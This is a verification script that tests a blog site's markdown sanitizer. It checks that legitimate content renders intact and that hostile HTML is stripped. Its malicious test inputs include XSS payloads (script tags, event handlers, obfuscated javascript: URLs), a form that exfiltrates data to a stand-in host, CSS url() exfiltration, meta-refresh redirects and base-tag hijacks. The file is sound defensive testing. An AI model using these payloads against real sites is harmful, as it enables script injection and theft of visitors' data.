// Diagnostic + verification (not shipped): proves the sanitizer lets legitimate
// content through unchanged and neutralises malicious content. Uses Astro's real
// markdown pipeline so the result reflects what the site actually builds.
import { createMarkdownProcessor } from '@astrojs/markdown-remark';
import rehypeSanitize from 'rehype-sanitize';
import rehypeRawReparse from '../src/lib/rehype-raw-reparse.mjs';
import rehypeFixBlankTargets from '../src/lib/rehype-fix-blank-targets.mjs';
import remarkLegacyShortcodes from '../src/lib/remark-legacy-shortcodes.mjs';
import rehypeLegacyShortcodes from '../src/lib/rehype-legacy-shortcodes.mjs';
import schema from '../src/lib/sanitize-schema.mjs';

const p = await createMarkdownProcessor({
  remarkPlugins: [remarkLegacyShortcodes],
  rehypePlugins: [rehypeLegacyShortcodes, rehypeRawReparse, [rehypeSanitize, schema], rehypeFixBlankTargets],
});
const render = async (md) => (await p.render(md)).code;

let failed = 0;
const mustNotContain = async (label, md, needles) => {
  const out = await render(md);
  const hits = needles.filter((n) => out.includes(n));
  if (hits.length) failed++;
  console.log('  ' + (hits.length ? 'LEAKED!! ' : '  ok     ') + label.padEnd(44) + (hits.length ? 'still has: ' + hits.join(', ') : ''));
};
const mustContain = async (label, md, needles) => {
  const out = await render(md);
  const missing = needles.filter((n) => !out.includes(n));
  if (missing.length) failed++;
  console.log('  ' + (missing.length ? 'BROKEN!! ' : '  ok     ') + label.padEnd(44) + (missing.length ? 'missing: ' + missing.join(', ') : ''));
};

console.log('=== malicious content must be neutralised ===');
await mustNotContain('raw <script>', '<script>window.x=1</script>', ['<script', 'window.x']);
await mustNotContain('img onerror', '<img src=x onerror="window.x=1">', ['onerror', 'window.x']);
await mustNotContain('svg onload', '<svg onload="window.x=1"></svg>', ['<svg', 'onload']);
await mustNotContain('iframe', '<iframe src="https://evil.example/"></iframe>', ['<iframe', 'evil.example']);
await mustNotContain('object', '<object data="https://evil.example/x"></object>', ['<object', 'evil.example']);
await mustNotContain('embed', '<embed src="https://evil.example/x">', ['<embed', 'evil.example']);
await mustNotContain('form + input (data exfil)', '<form action="https://evil.example/collect"><input name="q"><button>go</button></form>', ['<form', '<input', '<button', 'evil.example']);
await mustNotContain('raw javascript: href', '<a href="javascript:alert(1)">x</a>', ['javascript:']);
await mustNotContain('markdown javascript: link', '[x](javascript:alert(1))', ['javascript:']);
await mustNotContain('obfuscated javascript: w/ tab', '<a href="java\tscript:alert(1)">x</a>', ['script:alert']);
await mustNotContain('data: URL img', '<img src="data:text/html,<script>alert(1)</script>">', ['data:', '<script']);
await mustNotContain('vbscript: href', '<a href="vbscript:msgbox(1)">x</a>', ['vbscript:']);
await mustNotContain('style tag', '<style>body{background:url(//evil)}</style>', ['<style', 'evil']);
await mustNotContain('style attr: url() exfil', '<span style="background:url(//evil.example/p)">x</span>', ['url(', 'evil.example']);
await mustNotContain('style attr: position overlay', '<span style="position:fixed;top:0;left:0;width:100%;height:100%">x</span>', ['position', 'fixed']);
await mustNotContain('style attr: expression', '<span style="width:expression(alert(1))">x</span>', ['expression']);
await mustNotContain('style attr: @import', '<span style="@import url(//evil)">x</span>', ['@import', 'url(']);
await mustNotContain('meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil">', ['<meta', 'refresh']);
await mustNotContain('base tag hijack', '<base href="https://evil.example/">', ['<base', 'evil.example']);
await mustNotContain('video/audio/source', '<video src="https://evil/v"><source src="https://evil/s"></video>', ['<video', '<source', 'evil']);
await mustNotContain('math/svg foreignObject', '<svg><foreignObject><body><img src=x onerror=alert(1)>', ['<svg', 'foreignObject', 'onerror']);
await mustNotContain('arbitrary class (clickjack styling)', '<div class="music-player is-open site-nav">x</div>', ['class="music-player', 'is-open', 'site-nav']);
await mustNotContain('arbitrary id (DOM clobbering)', '<div id="main">x</div><h2 id="toc-heading">x</h2>', ['id="main"']);
await mustNotContain('event handler any case', '<div OnClick="x" onmouseover="y">z</div>', ['OnClick', 'onclick', 'onmouseover']);
await mustNotContain('a target not _blank', '<a href="https://a.com" target="_top">x</a>', ['target=']);
await mustNotContain('a rel openener', '<a href="https://a.com" rel="opener">x</a>', ['opener']);
await mustContain('target=_blank gets noopener patched', '<a href="https://a.com" target="_blank">x</a>', ['rel="noopener noreferrer"']);
await mustNotContain('template/noscript', '<template><img src=x onerror=alert(1)></template><noscript><p>x</p></noscript>', ['<template', '<noscript', 'onerror']);
await mustNotContain('details w/ ontoggle', '<details ontoggle="alert(1)" open><summary>s</summary>x</details>', ['ontoggle']);
await mustNotContain('textarea/script via form', '<textarea></textarea><select><option>x</option></select>', ['<textarea', '<select', '<option']);

console.log('=== legitimate content must render intact ===');
await mustContain('code block (shiki)', '```js\nconst a = 1;\n```', ['<pre class="astro-code', 'tabindex="0"', 'data-language="js"', '<span class="line"', 'style="color:']);
await mustContain('heading anchor id', '## 标题一', ['<h2 id="标题一">']);
await mustContain('em / strong / code', '*a* **b** `c`', ['<em>a</em>', '<strong>b</strong>', '<code>c</code>']);
await mustContain('link https', '[x](https://a.com/p?q=1)', ['<a href="https://a.com/p?q=1">']);
await mustContain('relative link', '[x](/posts/a/)', ['href="/posts/a/"']);
await mustContain('anchor link', '[x](#标题一)', ['href="#']);
await mustContain('image https', '![alt](https://a.com/i.png)', ['<img src="https://a.com/i.png"', 'alt="alt"']);
await mustNotContain('image data: blocked', '![x](data:image/svg+xml,<svg onload=alert(1)>)', ['<svg', 'onload']);
await mustContain('list / blockquote / hr', '- a\n- b\n\n> q\n\n---', ['<ul>', '<li>a</li>', '<blockquote>', '<hr']);
await mustContain('table', '| a | b |\n| - | - |\n| 1 | 2 |', ['<table>', '<th>', '<td>']);
await mustContain('task list', '- [ ] a\n- [x] b', ['task-list-item']);
await mustContain('details/summary (folding)', '<details><summary>展开</summary>内容</details>', ['<details>', '<summary>']);
await mustContain('footnote-free br / kbd / sub / sup', 'a<br>b <kbd>k</kbd> x<sub>1</sub> y<sup>2</sup>', ['<br>', '<kbd>', '<sub>', '<sup>']);
// 短代码用例在 scripts/test-shortcodes.mjs（那边挂着完整的短代码管线）
await mustContain('cjk in code/text', '```md\n标题：内容\n```\n\n中文段落', ['标题', '中文段落']);

console.log('\n' + (failed ? 'FAILURES: ' + failed : 'ALL SANITIZER CHECKS PASSED'));
process.exit(failed ? 1 : 0);
